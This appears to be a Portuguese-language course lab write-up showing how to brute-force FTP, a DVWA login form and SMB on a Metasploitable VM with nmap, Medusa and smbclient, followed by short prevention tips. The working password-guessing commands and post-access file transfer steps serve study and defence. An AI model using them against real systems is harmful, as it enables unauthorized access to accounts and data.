# Brute-force-com-Medusa-e-Kali-Linux
Estudo de vulnerabilidades em diferentes tipos de serviços.

A seguir, serão demonstrados exemplos passo a passo de uma simulação de ataques utilizando Kali Linux e Metasploitable, como forma de estudo de cybersegurança para o curso Santander - Cibersegurança do Zero a prática.

## FTP
Ao utilizar o comando abaixo, é possível verificar se as diferentes portas especificadas após o parâmetro -p, estão abertas:
```shell
nmap -sV -p 21,22,80,445,139 192.168.56.102
```
Após verificar que a porta do serviço FTP está aberta, é possível iniciar o processo de tentativa de acesso ao FTP. Primeiramente, serão criados dois arquivos, um para as possíveis combinações de usuário e outro para as senhas: 
```shell 
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```
```shell
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Para adicionar mais combinações, basta adicionar \n e o usuário ou senha desejados, como por exemplo:
```shell
echo -e "123456\npassword\nqwerty\nmsfadmin\nadmin\n123" > pass.txt
```

Ou ainda, após a criação do arquivo, é possível editá-lo diretamente navegando até o arquivo pela interface gráfica, ou pelo comando:
```shell
vim pass.txt
```

Dentro do arquivo, i para entrar no modo de inserção, e ESC, depois :wq, para salvar e fechar o arquivo.

Após isso, ao utilizar o comando abaixo, o medusa irá tentar acessar o serviço ftp, utilizando 6 threads e as combinações de usuário/senha criados nos arquivos anteriores:
```shell
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

Caso apareça [SUCCESS], a combinação é válida, então ao usar o comando abaixo, uma conexão será estabelecida após digitar usuário e senha:
```shell
ftp 192.168.56.102
```

## Formulário Web
É possível utilizar as mesmas listas de usuário e senha criadas anteriormente, e ao utilizar o comando abaixo, será possível tentar acessar o formulário de login, com o usuário e senha válidos indicados na saída do comando:
```shell
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```
Caso dê [SUCCESS], a combinação é válida
## SMB
Ao utilizar o comando abaixo, é possível testar o acesso ao serviço SMB, utilizando uma lista de usuários e senhas:
```shell
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M smbnt -t 2 -T 50
```

Se umas delas der sucesso, é possível listar as pastas compartilhadas com o comando:
```shell
smbclient -L //192.168.56.102 -U msfadmin
```

Após isso é possível acessar a pasta com o comando abaixo, sendo /msfadmin o nome da pasta sendo acessada:
```shell
smbclient //192.168.56.102/msfadmin -U msfadmin
```

Depois disso, é possível navegar, baixar e até fazer upload de arquivos no servidor:
Download:
```shell
get ./arquivo.txt
```

Upload:
```shell
put ./arquivoNovo.txt
```

## ❓ Formas de prevenção
- Para evitar acessos indesejados ao serviço de FTP, é possível fechar a porta caso não esteja sendo utilizada, ou utilizar protocolos mais seguros como o SFTP, que criptografa a conexão.
- Para formulários web, existe o https, que também utiliza criptografia, além de medidas de segurança, como bloqueio de acesso após repetidas tentativas falhas.
- Para SMB, pode-se adotar medidas de segurança como senhas fortes, com data de expiração, ou autenticação de dois fatores.

